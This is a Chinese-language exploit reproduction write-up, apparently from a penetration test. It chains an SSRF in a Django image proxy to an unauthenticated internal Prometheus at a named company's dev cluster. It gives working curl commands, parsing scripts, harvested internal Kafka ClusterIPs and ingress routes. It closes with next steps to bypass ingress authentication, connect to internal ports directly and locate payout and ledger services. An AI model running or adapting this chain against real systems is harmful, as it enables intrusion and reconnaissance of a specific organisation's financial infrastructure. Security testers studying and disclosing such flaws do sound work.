# Prometheus /api/v1/query + /api/v1/label 未鉴权（dev 集群，经图片代理 SSRF）

## 1. 漏洞本质

`prometheus.<cluster>.<env>.<brand>.pro`（本例 mt-dev 集群）部署在 K8s 私有 ingress，
**未挂任何认证**（无 basic auth / OAuth2 proxy / IP 白名单），`/api/v1/*` 对集群内网匿名可读。

配合站上可回显的 SSRF（本例自研 Django 图片代理 `/cdn/images/<hash>/?url=`），
攻击者从公网匿名执行任意 PromQL，直接读取 kube-state-metrics 暴露的：
- `kube_service_info` → 全量 Service 的 ClusterIP
- `kube_ingress_path` → host / namespace / service_name / service_port 路由表
- `kube_pod_info` → pod IP 与节点拓扑

```
公网匿名 → SSRF（/cdn/images/<hash>/?url=）→ 内网 Prometheus /api/v1/query → k8s Service 与 ingress 地图
```

与 `/api/v1/targets` 的区别：targets 给的是 scrape 目标的 pod IP:port；
`kube_ingress_path` 给的是**业务入口域名 → 后端 Service:port**，更贴近"从哪打进去"。

## 2. 前置条件

- 已有可回显响应体的内网 SSRF（hash 任意，仅作缓存键）；
- SSRF 出口能解析并访问 `prometheus.<cluster>.<env>.<brand>.pro`；
- 本机若有系统代理，必须 `curl --noproxy '*'`；
- PromQL 必须 URL 编码（`curl -G --data-urlencode`）。

## 3. 复现

```bash
H=$(openssl rand -hex 8)
SSRF="https://<SSRF_HOST>/cdn/images/$H/"
PROM="http://prometheus.mt-dev.ue2.monkeytilt.pro"

# ① 阴性对照：不带 url → 404 "Image not found"（7KB 左右）
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$SSRF"

# ② 探活 / 无鉴权判据
curl -sS --noproxy '*' -G --data-urlencode "url=$PROM/api/v1/query?query=up" "$SSRF" | head -c 300
# => 200 application/json, {"status":"success","data":{"resultType":"vector",...}}

# ③ Service ClusterIP 地图（按 namespace 切片）
curl -sS --noproxy '*' -G \
  --data-urlencode "url=$PROM/api/v1/query?query=kube_service_info{namespace=\"kafka\"}" \
  "https://<SSRF_HOST>/cdn/images/$(openssl rand -hex 8)/" -o svc.json

# ④ 全量 ingress → service → port 路由表
curl -sS --noproxy '*' -m 60 -G \
  --data-urlencode "url=$PROM/api/v1/query?query=kube_ingress_path" \
  "https://<SSRF_HOST>/cdn/images/$(openssl rand -hex 8)/" -o ingress.json

# ⑤ pod 拓扑 / label 枚举
curl -sS --noproxy '*' -G --data-urlencode "url=$PROM/api/v1/query?query=kube_pod_info" "$SSRF"
curl -sS --noproxy '*' -G --data-urlencode "url=$PROM/api/v1/label/namespace/values" "$SSRF"
curl -sS --noproxy '*' -G --data-urlencode "url=$PROM/api/v1/label/__name__/values" "$SSRF"
```

## 4. 解析

```python
import json
d = json.load(open('ingress.json'))
print('rows', len(d['data']['result']))
for r in d['data']['result']:
    m = r['metric']
    print(m.get('host'), m.get('namespace'), m.get('service_name'), m.get('service_port'))
```

```python
import json
d = json.load(open('svc.json'))
for r in d['data']['result']:
    m = r['metric']
    print(m.get('namespace'), m.get('service'), m.get('cluster_ip'))
```

## 5. 判据

| 现象 | 结论 |
|---|---|
| 无 url → 404 "Image not found" | SSRF 对照成立，出站由 url 驱动 |
| `/api/v1/query?query=up` → 200 + `"status":"success"` | 该 Prometheus 无鉴权 |
| `kube_service_info{namespace="X"}` → data.result 含 service/namespace/cluster_ip | Service 地图泄露 |
| `kube_ingress_path` → 多条 host/service_name/service_port | ingress 路由表泄露 |
| 换 namespace / 换 PromQL 结果随之变化 | 实时查询，非缓存假象 |
| 401/403 或 200 但是 HTML 登录页 | 有鉴权，**不要记成泄露** |
| 不存在的内网主机 → 7KB "Page Not Found" HTML | 假阳性排除样本 |

## 6. 实证（本次）

- `?query=up` → 200 application/json、119,263B，`resultType: vector`；
- `?query=kube_service_info{namespace="kafka"}` → 200、3,715B、13 条，例：
  `kafka-connect-connect-api 172.20.102.114`、
  `kafka-kafka-external-bootstrap 172.20.24.246`、
  `kafka-kafka-brokers-external-1 172.20.70.68`、
  `kafka-kafka-brokers-external-0 172.20.180.210`；
- `?query=kube_ingress_path` → 200、26,509B、82 行，例：
  `kafka.<env> → kafka-ui:80`、`data-core.<env> → data-core-flower:5555`、
  `beta.<brand> → monkeytilt-admin-api:8000`；覆盖 mt-preview、kafka、mt-data、
  litchimp、mt-admin、tiltrips-ledger-api 等命名空间（去重后约 53 条 ingress）。
- 阴性对照：不带 url 的同路径 → 404、7,194B "Image not found"。

## 7. 后续可做的事

- 按 `kube_ingress_path` 的 host 清单逐个探活，优先 `kafka-ui`、`connect-api`、
  `ledger-api`、`*-admin*`、`flower` 这类管理面；
- 用 `kube_service_info` 的 ClusterIP + `kube_pod_info` 的 pod IP 绕过 443 ingress 认证层，
  直连内部端口（8000/8080/8083/9090/5555 等），定位出款/账本服务；
- `kube_ingress_path` 里的 `service_port` 常直接暴露后端真实端口，是绕开前置代理的关键；
- 与 `/api/v1/targets`、`status/config` 交叉，补全 job、scrape 与 remote_write 目标；
- 全程只读 GET，不做任何写操作。

## 8. 失败常见原因

1. 系统代理劫持 → `--noproxy '*'`；
2. PromQL 未编码，`&` / `"` 截断 → `curl -G --data-urlencode`；
3. hash 命中旧缓存 → 每次用 `openssl rand -hex 8`；
4. 内网 DNS 不通 → 先试同网段其它私有 ingress 域名；
5. 无 `kube_*` 指标（未部署 kube-state-metrics）→ 先
   `GET /api/v1/label/__name__/values` grep `kube_`，或退回 `/api/v1/targets`；
6. 响应过大超时 → `-m 60` 先落盘再解析，慎用 `query_range`。
